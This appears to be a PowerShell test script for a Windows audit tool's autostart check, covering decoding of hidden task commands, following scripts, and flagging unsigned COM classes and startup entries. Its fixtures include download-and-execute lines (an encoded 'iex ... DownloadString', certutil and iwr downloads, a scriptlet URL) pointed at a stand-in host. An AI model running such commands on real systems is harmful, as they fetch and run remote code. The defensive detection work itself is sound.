# Check of Full-Audit.ps1's step 8 (what starts by itself, and what that calls): a task's hidden (base64) command is decoded, the
# script a task runs is read and what it calls in turn (a program outside Windows without a valid signature, a download, more hidden
# text) is a finding; start places such as shell extensions, WMI MOFs and a user's own file type command, and machine COM classes,
# are findings when they load an unsigned file from outside Windows; a member reads the domain's policies from SYSVOL.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-AuditStep08StartPlaces.ps1   (no admin rights; writes only under TEMP)
param([string]$Audit = (Join-Path (Split-Path $PSScriptRoot) 'Full-Audit.ps1'))
. (Join-Path $PSScriptRoot 'lib/AuditSteps.ps1')
. ([scriptblock]::Create((Get-AuditCode $Audit -Function 'ConvertFrom-B64', 'Get-EncodedText', 'Get-NamedPaths', 'Get-CommandFollow', 'Get-StartPlaceFindings', 'Get-ComFindings', 'Test-OutsidePath', 'Get-OutsidePaths', 'Shorten', 'Show-SysvolPolicies', 'Get-GpoScripts', 'Get-GpoPreferences' -Variable 'ScriptExtRx', 'DownloadRx', 'ScorerRx', 'KnownGoodPathRx')))
$env:windir = 'C:\Windows'; $env:ProgramFiles = 'C:\Program Files'; ${env:ProgramFiles(x86)} = 'C:\Program Files (x86)'
function Sig($p) { if ($p -match '(?i)\\Windows\\|ok\.exe|vendor\.dll') { 'Valid|Microsoft Windows' } elseif ($p -match 'gone') { 'missing' } else { 'NotSigned|' } }
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('iex (New-Object Net.WebClient).DownloadString("http://server1.example/a")'))
$f = @(Get-CommandFollow 'task \ExampleSync' "powershell.exe -NoP -W Hidden -enc $enc")
Check (@($f | Where-Object { $_.Flag -and $_.Text -match '^Hidden command in task \\ExampleSync: .*DownloadString' }).Count -eq 1) "the encoded command is not decoded: $($f.Text -join ' / ')"
$files = @{ 'C:\ExampleCo\sync.ps1' = "`$x = 'C:\ProgramData\ExampleCo\helper.exe'`r`nStart-Process C:\ExampleCo\ok.exe`r`n& `$x -q"; 'C:\ExampleCo\get.bat' = 'certutil -urlcache -f http://server1.example/b.exe C:\Users\Public\b.exe'
    'C:\Windows\System32\stock.cmd' = 'C:\Windows\System32\cmd.exe /c echo ok' }
$read = { param($p) $files[$p] }
$g = @(Get-CommandFollow 'task \ExampleSync' 'powershell.exe -File "C:\ExampleCo\sync.ps1"' @() $read)
Check (@($g | Where-Object { $_.Flag -and $_.Text -eq 'Second stage: task \ExampleSync -> C:\ExampleCo\sync.ps1 -> C:\ProgramData\ExampleCo\helper.exe [NotSigned|]' }).Count -eq 1) "the unsigned program the script calls is not a finding: $($g.Text -join ' / ')"
Check (-not @($g | Where-Object { $_.Flag -and $_.Text -match 'ok\.exe' })) 'a signed program the script calls is a finding'
$h = @(Get-CommandFollow 'task \Nightly' 'cmd.exe /c get.bat' @('C:\ExampleCo') $read)
Check (@($h | Where-Object { $_.Flag -and $_.Text -match '^Second stage: task \\Nightly -> C:\\ExampleCo\\get\.bat downloads: certutil' }).Count -eq 1) "the download of a script found by its working folder: $($h.Text -join ' / ')"
Check (-not @(Get-CommandFollow 'task \Stock' 'C:\Windows\System32\stock.cmd' @() $read | Where-Object Flag)) 'a stock script gives a finding'
$items = @([pscustomobject]@{ Place = 'Shell extension * ContextMenuHandlers'; Name = 'ExampleMenu'; Path = 'C:\ProgramData\ExampleCo\menu.dll' },
    [pscustomobject]@{ Place = 'Shell extension * ContextMenuHandlers'; Name = 'Vendor'; Path = 'C:\ExampleApp\vendor.dll' },
    [pscustomobject]@{ Place = 'Shell extension (Approved list)'; Name = 'Stock'; Path = '%SystemRoot%\System32\shell32.dll' },
    [pscustomobject]@{ Place = 'WMI Autorecover MOF'; Name = 'x.mof'; Path = 'C:\ExampleCo\x.mof' }, [pscustomobject]@{ Place = 'WMI Autorecover MOF'; Name = 'cimwin32.mof'; Path = 'C:\Windows\system32\wbem\cimwin32.mof' },
    [pscustomobject]@{ Place = "a user's file type command (S-1-5-21-1)"; Name = 'ms-settings open'; Path = 'C:\Windows\System32\cmd.exe /c C:\Users\alice\x.bat'; Always = $true },
    [pscustomobject]@{ Place = 'App Paths'; Name = 'scorer.exe'; Path = 'C:\Bluefire\scorer.exe' })
$s = @(Get-StartPlaceFindings $items | ForEach-Object Name)
Check (($s -join ',') -eq 'ExampleMenu,x.mof,ms-settings open') "start place findings: $($s -join ', ')"
$com = @([pscustomobject]@{ Clsid = '{1}'; Name = 'ExampleCom'; Kind = 'InprocServer32'; Path = 'C:\Users\alice\AppData\Roaming\c.dll'; View = 'Registry64' },
    [pscustomobject]@{ Clsid = '{2}'; Name = 'Vendor'; Kind = 'LocalServer32'; Path = '"C:\ExampleApp\ok.exe" /automation'; View = 'Registry32' },
    [pscustomobject]@{ Clsid = '{3}'; Name = 'Gone'; Kind = 'InprocServer32'; Path = 'C:\Old\gone.dll'; View = 'Registry64' }, [pscustomobject]@{ Clsid = '{4}'; Name = 'Sct'; Kind = 'ScriptletURL'; Path = 'http://server1.example/s.sct'; View = 'Registry64' })
$c = @(Get-ComFindings $com)
Check ($c.Count -eq 2 -and $c[0] -match '^COM class \{1\} ExampleCom' -and $c[1] -match 'scriptlet') "COM findings: $($c -join ' / ')"
# a member reads every policy of the domain, scripts followed one level
$root = Join-Path ([IO.Path]::GetTempPath()) "as8-$PID"; $sep = [IO.Path]::DirectorySeparatorChar
try {
    $pol = Join-Path $root 'Policies'; $gd = Join-Path $pol '{11111111-2222-3333-4444-555555555555}'
    $sd = Join-Path $gd ('MACHINE' + $sep + 'Scripts'); $null = New-Item -ItemType Directory -Force (Join-Path $sd 'Startup')
    Set-Content -LiteralPath (Join-Path $sd 'scripts.ini') "[Startup]`r`n0CmdLine=agent.bat`r`n0Parameters=" -Encoding Unicode
    Set-Content -LiteralPath (Join-Path (Join-Path $sd 'Startup') 'agent.bat') 'powershell -c "iwr http://server1.example/x -OutFile C:\ProgramData\x.exe"'
    $code = (Get-Command Show-SysvolPolicies).Definition
    if ($sep -eq '/') { $code = $code -replace '\$sc\\(Scripts|Preferences)', '$$sc/$1' -replace '(Scripts)\\\$ini', '$1/$$ini' }
    function Show-SysvolPolicies2([string]$Root, $Gpos = @(), [string]$Script = '') { }
    Set-Item function:Show-SysvolPolicies2 ([scriptblock]::Create("param([string]`$Root, `$Gpos = @(), [string]`$Script = '')`n$code"))
    $script:flags = @(); Show-SysvolPolicies2 $pol @() ''
    Check (@($script:flags -match "^Domain policy '\{11111111-2222-3333-4444-555555555555\}' MACHINE Startup script: agent\.bat").Count -eq 1) "the policy's startup script: $($script:flags -join ' / ')"
    Check (@($script:flags -match '^Second stage: .*agent\.bat downloads: powershell -c "iwr').Count -eq 1) "the startup script is not followed: $($script:flags -join ' / ')"
} finally { Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue }
Stop-AuditTest 'Full-Audit step 8: hidden commands decoded, task and policy scripts followed one level, more start places and COM classes flagged when they load unsigned files from outside Windows'
